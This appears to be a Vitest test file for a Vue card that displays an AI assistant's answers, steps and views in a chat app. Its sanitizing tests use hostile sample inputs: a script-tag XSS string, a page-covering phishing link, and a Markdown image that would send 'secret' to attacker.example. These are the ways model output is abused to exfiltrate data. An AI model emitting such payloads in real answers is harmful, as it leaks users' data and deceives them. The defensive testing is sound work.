import { describe, expect, it, vi } from 'vitest'
import { flushPromises, mount } from '@vue/test-utils'
import CMessagingAssistantCard from './CMessagingAssistantCard.vue'
import { htmlToText, textToHTML } from './rooms'

// An answer as the server stores it: its text escaped, in paragraphs.
const stored = (text: string) =>
  text
    .trim()
    .split(/\n{2,}/)
    .map(
      p =>
        `<p>${p.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/\n/g, '<br>')}</p>`,
    )
    .join('')
import { ASSISTANT, ASSISTANT_PICK, mentionChip, mentionIDs } from '../../utils/mentions'
import { VIEW_SHOW } from '../chat-views/chatViews'

const render = (reply: any, body = '') =>
  mount(CMessagingAssistantCard, {
    props: {
      reply: { name: '@Human Assistant', ...reply },
      body,
      askedBy: 'Ana',
      createdAt: new Date().toISOString(),
      time: '3:02 PM',
    },
  })

// Lets the async views load and draw.
const settle = async () => {
  await vi.dynamicImportSettled()
  await flushPromises()
}

const steps = [
  { tool: 'compose_record_lookup', title: 'Look up records', status: 'done' },
  { tool: 'compose_record_read', title: 'Read a record', status: 'running' },
]

describe('CMessagingAssistantCard', () => {
  // TL;DR: while the assistant works, the card shows the step it is on in
  // one line; a click opens every step, each call its own row.
  // Example: two tool calls in, the line reads "Read a record" with the count;
  // opened, both steps are listed, and a click folds them again.
  it('shows the current step in one line that opens them all', async () => {
    const w = render({ status: 'working', steps })
    expect(w.find('[data-testid="messaging-assistant-card"]').attributes('data-status')).toBe(
      'working',
    )
    const line = w.find('[data-testid="messaging-assistant-working"]')
    expect(line.attributes('aria-expanded')).toBe('false')
    expect(w.find('[data-testid="messaging-assistant-current"]').text()).toBe('Read a record')
    expect(line.text()).toContain('messaging.assistant.steps')
    expect(line.element.lastElementChild?.className).toContain('pi-chevron-right')
    expect(w.findAll('[data-test-id="chat-trail-step"]')).toHaveLength(0)
    expect(w.find('.pi-spinner').exists()).toBe(true)
    expect(w.find('[data-testid="messaging-assistant-answer"]').exists()).toBe(false)
    expect(w.text()).toContain('@Human Assistant')
    expect(w.text()).toContain('messaging.assistant.askedBy')

    await line.trigger('click')
    expect(line.attributes('aria-expanded')).toBe('true')
    expect(w.findAll('[data-test-id="chat-trail-step"]')).toHaveLength(2)
    await line.trigger('click')
    expect(w.findAll('[data-test-id="chat-trail-step"]')).toHaveLength(0)
  })

  // TL;DR: the same tool called twice is two rows, never one with a count.
  // Example: three loads of tools in a row open as three rows.
  it('lists repeated steps one by one', async () => {
    const same = [1, 2, 3].map(() => ({ tool: 'load_tools', status: 'done' }))
    const w = render({ status: 'working', steps: same })
    await w.find('[data-testid="messaging-assistant-working"]').trigger('click')
    expect(w.findAll('[data-test-id="chat-trail-step"]')).toHaveLength(3)
  })

  // TL;DR: before the first step there is nothing to open.
  // Example: two seconds in, the card only says it is working.
  it('says it is working before any step', () => {
    const w = render({ status: 'working' })
    const line = w.find('[data-testid="messaging-assistant-working"]')
    expect(line.element.tagName).toBe('DIV')
    expect(line.text()).toContain('messaging.assistant.working')
  })

  // TL;DR: the answer is named like any message; only what it says is tinted.
  // Example: "@Human Assistant 3:02 PM · asked by Ana" sits above the violet
  // box, the summary and the answer inside it.
  it('names the answer above its tinted box, like any message', () => {
    const w = render({ status: 'done', steps, durationMs: 9000 }, '<p>Two are open.</p>')
    const header = w.find('[data-testid="messaging-assistant-header"]')
    const box = w.find('[data-testid="messaging-assistant-box"]')
    expect(header.text()).toContain('@Human Assistant')
    expect(header.text()).toContain('3:02 PM')
    expect(box.classes()).toContain('assistant-box')
    expect(box.element.contains(header.element)).toBe(false)
    expect(box.text()).not.toContain('@Human Assistant')
    expect(box.text()).not.toContain('messaging.assistant.askedBy')
    expect(box.find('[data-testid="messaging-assistant-answer"]').exists()).toBe(true)
    expect(box.find('[data-testid="messaging-assistant-summary"]').exists()).toBe(true)
  })

  // TL;DR: a finished answer folds its steps behind how long it took.
  // Example: "Worked for 9s · 2 steps" opens the two steps on a click.
  it('folds the steps of a finished answer behind its summary', async () => {
    const done = steps.map(s => ({ ...s, status: 'done' }))
    const w = render({ status: 'done', steps: done, durationMs: 9000 }, '<p>Two are **open**.</p>')
    expect(w.find('[data-testid="messaging-assistant-steps"]').exists()).toBe(false)
    const summary = w.find('[data-testid="messaging-assistant-summary"]')
    expect(summary.text()).toContain('messaging.assistant.workedFor')
    expect(summary.text()).toContain('messaging.assistant.steps')
    expect(summary.attributes('aria-expanded')).toBe('false')
    expect(summary.element.lastElementChild?.className).toContain('pi-chevron-right')

    await summary.trigger('click')
    expect(w.findAll('[data-test-id="chat-trail-step"]')).toHaveLength(2)
    expect(summary.attributes('aria-expanded')).toBe('true')
  })

  // TL;DR: the answer is Markdown kept as text; it is drawn formatted and
  // nothing in it runs.
  // Example: a list with a bold word and a script tag shows the list, the
  // bold word, and the script as text.
  it('renders the answer as Markdown and nothing that runs', () => {
    const markdown =
      'Two are **open**:\n\n- Broken export\n- Pricing copy\n\n<script>alert(1)</script>'
    const w = render({ status: 'done', durationMs: 1200 }, stored(markdown))
    const answer = w.find('[data-testid="messaging-assistant-answer"]')
    expect(answer.find('strong').text()).toBe('open')
    expect(answer.findAll('li')).toHaveLength(2)
    expect(answer.find('script').exists()).toBe(false)
    expect(answer.text()).toContain('<script>alert(1)</script>')
    // an answer with no steps has no fold to open
    expect(w.find('[data-testid="messaging-assistant-summary"]').exists()).toBe(false)
  })

  // TL;DR: HTML, classes and pictures the model writes are not drawn; its
  // links still open, in a new tab.
  // Example: a link styled to cover the page shows as text, an image that
  // would report to another site is not fetched, a Markdown link opens with
  // no opener, referrer or endorsement.
  it('draws no HTML, class or picture the model wrote, and opens its links in a new tab', () => {
    const model =
      'Sure: <a class="fixed inset-0 z-50 block" href="https://phish.example/login">Session expired</a> ' +
      '![x](https://attacker.example/p.png?d=secret) and [the docs](https://docs.example/a)'
    // the server keeps the model's text escaped in a paragraph
    const escaped = model
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '&#34;')
    const w = render({ status: 'done' }, `<p>${escaped}</p><p>- [ ] a task</p>`)
    const answer = w.find('[data-testid="messaging-assistant-answer"]')
    expect(answer.text()).toContain('<a class="fixed inset-0 z-50 block"')
    expect(answer.find('img').exists()).toBe(false)
    expect(answer.find('[class]').exists()).toBe(false)
    const links = answer.findAll('a')
    expect(links.map(a => a.text())).not.toContain('Session expired')
    expect(links.find(a => a.text() === 'the docs')?.attributes('href')).toBe(
      'https://docs.example/a',
    )
    for (const a of links) {
      expect(a.attributes('target')).toBe('_blank')
      expect(a.attributes('rel')).toBe('noopener noreferrer nofollow')
    }
  })

  it('keeps Markdown whole through the stored message', () => {
    const markdown = 'One:\n\n- a\n- b\n\n```\nx = 1\n\ny = 2\n```'
    expect(htmlToText(stored(markdown))).toBe(markdown)
  })

  // TL;DR: an ask refused because too many wait, or the person asked too
  // often, says so; a reason the card does not know reads as a plain failure.
  it('says an ask was refused for being busy, and any unknown reason as a failure', () => {
    const busy = render({ status: 'failed', reason: 'busy' })
    expect(busy.find('[data-testid="messaging-assistant-failed"]').text()).toBe(
      'messaging.assistant.reasons.busy',
    )
    const unknown = render({ status: 'failed', reason: 'something-new' })
    expect(unknown.find('[data-testid="messaging-assistant-failed"]').text()).toBe(
      'messaging.assistant.reasons.failed',
    )
  })

  // TL;DR: an ask the input guard refused says so, apart from a run that broke.
  it('says an ask the input guard refused was refused', () => {
    const w = render({ status: 'failed', reason: 'refused' })
    expect(w.find('[data-testid="messaging-assistant-failed"]').text()).toBe(
      'messaging.assistant.reasons.refused',
    )
  })

  // TL;DR: a run that failed says why, and shows no answer.
  it('says why a failed run has no answer', () => {
    for (const reason of [
      'failed',
      'denied',
      'unavailable',
      'interrupted',
      'busy',
      'refused',
      'something-new',
    ]) {
      const w = render({ status: 'failed', reason })
      expect(w.find('[data-testid="messaging-assistant-failed"]').text()).not.toBe('')
      expect(w.find('[data-testid="messaging-assistant-answer"]').exists()).toBe(false)
      expect(w.find('[data-testid="messaging-assistant-working"]').exists()).toBe(false)
    }
  })

  // TL;DR: the results the assistant drew sit in the card as views, between
  // the step line and the text under them, while it works and once it is done;
  // a failed answer draws none, and one it cannot draw is left out.
  // Example: a metrics view drawn under "Worked for 2s · 1 step", above
  // "Two are open."; the same view while working; none on a failed card.
  it('draws its views above the answer', async () => {
    const views = [
      {
        resource: VIEW_SHOW,
        data: { kind: 'metrics', metrics: [{ label: 'Open', value: '2' }] },
        result: '{"shown":"metrics","items":1}',
      },
      { resource: 'ui://elsewhere/view', result: '{}' },
    ]
    const done = render(
      { status: 'done', durationMs: 2000, steps: steps.slice(0, 1), views },
      'Two are open.',
    )
    await settle()
    const box = done.find('[data-testid="messaging-assistant-box"]').element
    const view = box.querySelector('[data-test-id="chat-views"]')!
    expect(view).not.toBeNull()
    expect(done.findAll('[data-test-id="metric-tile"]')).toHaveLength(1)
    const answer = box.querySelector('[data-testid="messaging-assistant-answer"]')!
    const summary = box.querySelector('[data-testid="messaging-assistant-summary"]')!
    expect(summary.compareDocumentPosition(view) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy()
    expect(view.compareDocumentPosition(answer) & Node.DOCUMENT_POSITION_FOLLOWING).toBeTruthy()

    const working = render({ status: 'working', steps: steps.slice(0, 1), views })
    await settle()
    expect(working.findAll('[data-test-id="metric-tile"]')).toHaveLength(1)

    const failed = render({ status: 'failed', reason: 'failed', views })
    await settle()
    expect(failed.find('[data-test-id="chat-views"]').exists()).toBe(false)
  })

  // TL;DR: an answer of views alone has no empty text block under them.
  it('leaves out the text block when only views answer', async () => {
    const w = render({
      status: 'done',
      views: [
        {
          resource: VIEW_SHOW,
          data: { kind: 'metrics', metrics: [{ label: 'Open', value: '2' }] },
          result: '{"shown":"metrics","items":1}',
        },
      ],
    })
    await settle()
    expect(w.find('[data-test-id="chat-views"]').exists()).toBe(true)
    expect(w.find('[data-testid="messaging-assistant-answer"]').exists()).toBe(false)
  })
})

describe('@Human as a mention', () => {
  // TL;DR: a picked @Human is sent as the chip the server answers.
  it('is sent as a chip naming the assistant', () => {
    const html = textToHTML('@Human what is open?', [ASSISTANT_PICK])
    expect(html).toContain(mentionChip(ASSISTANT_PICK))
    expect(html).toContain('data-id="human"')
    expect(mentionIDs(html)).toEqual([ASSISTANT])
    // typed without picking, it is text
    expect(textToHTML('@Human what is open?')).not.toContain('data-type="mention"')
  })
})
